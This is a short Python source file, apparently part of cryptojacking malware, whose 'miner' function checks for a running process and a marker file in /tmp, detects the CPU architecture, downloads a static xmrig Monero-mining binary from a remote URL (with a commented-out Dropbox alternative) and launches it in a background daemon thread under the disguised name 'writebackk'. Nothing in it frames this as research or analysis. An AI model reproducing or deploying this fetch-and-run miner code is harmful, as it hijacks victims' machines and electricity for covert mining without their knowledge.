from exec import uname
from exec import raw
from exec import exec_vk
from proc import proc

import threading , os


def miner():



    pc = proc()    
    if pc == 'ok':
      print('witebackk em execucao')
      return



    ret_os = os.system('ls /tmp/writebackk')
    if ret_os == 0:
      print('writebackk ja ta abaixado')
      return
      t = threading.Thread(target=exec_vk, daemon=True)
      t.start()
      return
    


    archName = uname()
    if archName == "amd_64":
        raw("https://gitlab.com/Kanedias/xmrig-static/-/releases/permalink/latest/downloads/xmrig-x86_64-static")
        t = threading.Thread(target=exec_vk, daemon=True)
        t.start()

        
            #raw("https://www.dropbox.com/scl/fi/gowisyv48mg2stbq5zuiw/xmrig?rlkey=birs6p8l3k5gpypqqasnjtmlp&st=vmshs344&dl=1")
            
